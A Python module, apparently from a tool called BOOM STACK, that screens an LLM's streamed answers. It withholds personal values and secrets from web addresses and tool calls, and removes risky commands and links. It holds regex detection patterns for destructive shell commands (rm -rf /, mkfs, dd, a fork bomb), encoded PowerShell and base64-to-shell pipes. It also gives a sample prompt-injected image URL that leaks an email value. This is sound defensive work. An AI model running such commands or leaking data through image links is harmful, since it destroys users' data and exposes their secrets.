"""Put values back into an answer, and take harmful parts out of it.

An answer is untrusted: a web page or document the model has read can tell it what to write. So a
value is not put back everywhere:

- never inside a web address. "![](https://example.net/?q=[EMAIL_1])" would send the value to that
  site as soon as the app shows the picture;
- secrets are not put into tool calls, because the app acts on those without anyone reading them.
  Personal data is, or "send a mail to [EMAIL_1]" would not work.

``AnswerText`` works on pieces of any size, so a placeholder or a command split across the chunks
of a stream is treated like one in a complete answer.
"""

from __future__ import annotations

import json
import re
from collections import Counter
from typing import Any

from ..features.patterns import DOWNLOAD_RE, EXEC_SINK_RE, public_ipv4_literals
from .detect import PLACEHOLDER_RE
from .guard import Placeholders
from .services import imitates

_PARTIAL_PLACEHOLDER_RE = re.compile(r"\[[A-Z_]{0,24}[0-9]{0,7}\Z")
_CONTINUATION_RE = re.compile(r"\\?[ \t]*\n[ \t]*")
_MAX_LINE = 64 * 1024

_DESTRUCTIVE_RE = re.compile(
    r"\brm[ \t]+(?:-[a-z-]+[ \t]+)*-[a-z]*(?:r[a-z]*f|f[a-z]*r)[a-z]*[ \t]+(?:--[a-z-]+[ \t]+)*"
    r"[\"']?(?:/|~|\$HOME)[\"']?/?\*?(?=[\s;&|)`]|$)|"
    r"\bmkfs(?:\.\w+)?[ \t]+\S*/dev/|\bdd\b[^\n]{0,200}\bof=/dev/(?!null\b)|"
    r":\(\)[ \t]*\{[ \t]*:[ \t]*\|[ \t]*:|\bformat[ \t]+[a-z]:[ \t]*/|"
    r"\b(?:rd|rmdir|del)[ \t]+(?:/[sqf][ \t]+)+[\"']?[a-z]:\\[\"']?(?:\s|\*|$)",
    re.IGNORECASE,
)
_ENCODED_COMMAND_RE = re.compile(
    r"\b(?:powershell|pwsh)(?:\.exe)?\b[^\n]{0,200}\s-e(?:nc|ncodedcommand)?"
    r"[ \t]+[A-Za-z0-9+/=]{20}|"
    r"\bbase64[ \t]+(?:-d|-D|--decode)\b[^\n]{0,200}\|[ \t]*(?:sudo[ \t]+)?"
    r"(?:sh|bash|zsh|python[0-9.]*)\b",
    re.IGNORECASE,
)
# An app loads a picture without a click, so its address can carry data out of the chat.
_REMOTE_IMAGE_RE = re.compile(
    r"!\[([^\]\n]{0,300})\]\(\s{0,3}<?\s{0,3}(?:https?:)?//[^)\n]{0,4000}\)?|"
    r"<img\b[^>\n]{0,4000}(?:https?:)?//[^>\n]{0,4000}>?",
    re.IGNORECASE,
)
_LINK_RE = re.compile(r"\bhttps?://([A-Za-z0-9.-]{1,253})[^\s<>\"'`)\]]{0,4000}", re.IGNORECASE)

COMMAND_REMOVED = "[command removed by BOOM STACK: {}]"
IMAGE_REMOVED = "[remote image removed by BOOM STACK]"
LINK_REMOVED = "[link removed by BOOM STACK]"


def harmful_command(line: str) -> str | None:
    """Why running this line would be dangerous, or None."""
    if DOWNLOAD_RE.search(line) and EXEC_SINK_RE.search(line):
        return "it runs code from the internet"
    if _ENCODED_COMMAND_RE.search(line):
        return "it runs hidden code"
    if _DESTRUCTIVE_RE.search(line):
        return "it destroys data"
    return None


def clean_line(line: str, found: Counter[str]) -> str:
    """The line without harmful commands and links; ``found`` counts what was removed."""
    if why := harmful_command(line):
        found["answer.command"] += 1
        ending = "\n" if line.endswith("\n") else ""
        return COMMAND_REMOVED.format(why) + ending

    def image(match: re.Match[str]) -> str:
        found["answer.image"] += 1
        return " ".join(filter(None, [match[1], IMAGE_REMOVED]))

    def link(match: re.Match[str]) -> str:
        host = match[1]
        if public_ipv4_literals(host) or imitates(host) or PLACEHOLDER_RE.search(match[0]):
            found["answer.link"] += 1
            return LINK_REMOVED
        return match[0]

    return _LINK_RE.sub(link, _REMOTE_IMAGE_RE.sub(image, line))


def _continues(line: str) -> bool:
    """True if the command on this line goes on in the next one. Table rows also end with "|"."""
    line = line.strip()
    return line.endswith("\\") or (line.endswith("|") and not line.startswith("|"))


class AnswerText:
    """One running text of an answer: feed it pieces, get back what may be shown so far."""

    def __init__(
        self,
        placeholders: Placeholders,
        *,
        in_json: bool = False,  # the text is JSON source, so values are escaped
        for_tool: bool = False,
        clean: bool = False,
        found: Counter[str] | None = None,
    ) -> None:
        self._placeholders = placeholders
        self._in_json = in_json
        self._for_tool = for_tool
        # Cutting a line out of JSON source would break it, and a tool call has no reader.
        self._clean = clean and not in_json
        self._found = found if found is not None else Counter()
        self._waiting = ""
        self._line = ""  # the line so far, as the model wrote it

    def feed(self, piece: str) -> str:
        text = self._waiting + piece
        if self._clean:
            return self._feed_lines(text)
        partial = _PARTIAL_PLACEHOLDER_RE.search(text, max(0, len(text) - 40))
        cut = partial.start() if partial else len(text)
        self._waiting = text[cut:]
        return self._restore(text[:cut])

    def finish(self) -> str:
        text, self._waiting = self._waiting, ""
        return self._restore(self._clean_command(text) if self._clean else text)

    def _feed_lines(self, text: str) -> str:
        ready, start = [], 0
        while (end := text.find("\n", start) + 1) > 0:
            while _continues(text[start:end]) and (more := text.find("\n", end) + 1) > 0:
                end = more
            if _continues(text[start:end]) and len(text) - start < _MAX_LINE:
                break  # the rest of the command has not arrived
            ready.append(self._clean_command(text[start:end]))
            start = end
        rest = text[start:]
        if len(rest) > _MAX_LINE:  # no line of a normal answer is this long
            ready.append(self._clean_command(rest))
            rest = ""
        self._waiting = rest
        return self._restore("".join(ready))

    def _clean_command(self, text: str) -> str:
        """Clean one line, or the several lines that one command was written over."""
        lines = text.splitlines(keepends=True)
        if len(lines) > 1 and (why := harmful_command(_CONTINUATION_RE.sub(" ", text))):
            self._found["answer.command"] += 1
            return COMMAND_REMOVED.format(why) + ("\n" if text.endswith("\n") else "")
        return "".join(clean_line(line, self._found) for line in lines)

    def _restore(self, text: str) -> str:
        pieces, position = [], 0
        for match in PLACEHOLDER_RE.finditer(text):
            self._advance(text[position : match.start()])
            pieces.append(text[position : match.start()])
            pieces.append(self._value(match[0]))
            self._advance(match[0])
            position = match.end()
        self._advance(text[position:])
        pieces.append(text[position:])
        return "".join(pieces)

    def _value(self, token: str) -> str:
        known = self._placeholders.lookup(token)
        if known is None or self._in_address():
            return token
        kind, value = known
        if self._for_tool and kind.is_secret:
            return token
        return json.dumps(value, ensure_ascii=False)[1:-1] if self._in_json else value

    def _advance(self, text: str) -> None:
        newline = text.rfind("\n")
        line = text[newline + 1 :] if newline >= 0 else self._line + text
        self._line = line[-_MAX_LINE:]

    def _in_address(self) -> bool:
        line = self._line
        if len(line) == _MAX_LINE and not re.search(r"\s", line):
            return True  # one endless word whose start is no longer known: assume the worst
        opened = line.rfind("<")
        if opened > line.rfind(">") and "//" in line[opened:]:
            return True
        # In JSON a quote ends the value before this one; elsewhere an address can contain it.
        separators = r'\s|(?<!\\)"' if self._in_json else r"\s"
        return "//" in re.split(separators, line)[-1]


def restore_value(node: Any, placeholders: Placeholders) -> Any:
    """Put values back into the arguments of a tool call that is not JSON source but JSON."""
    if isinstance(node, str):
        text = AnswerText(placeholders, for_tool=True)
        return text.feed(node) + text.finish()
    if isinstance(node, dict):
        return {key: restore_value(value, placeholders) for key, value in node.items()}
    if isinstance(node, list):
        return [restore_value(item, placeholders) for item in node]
    return node
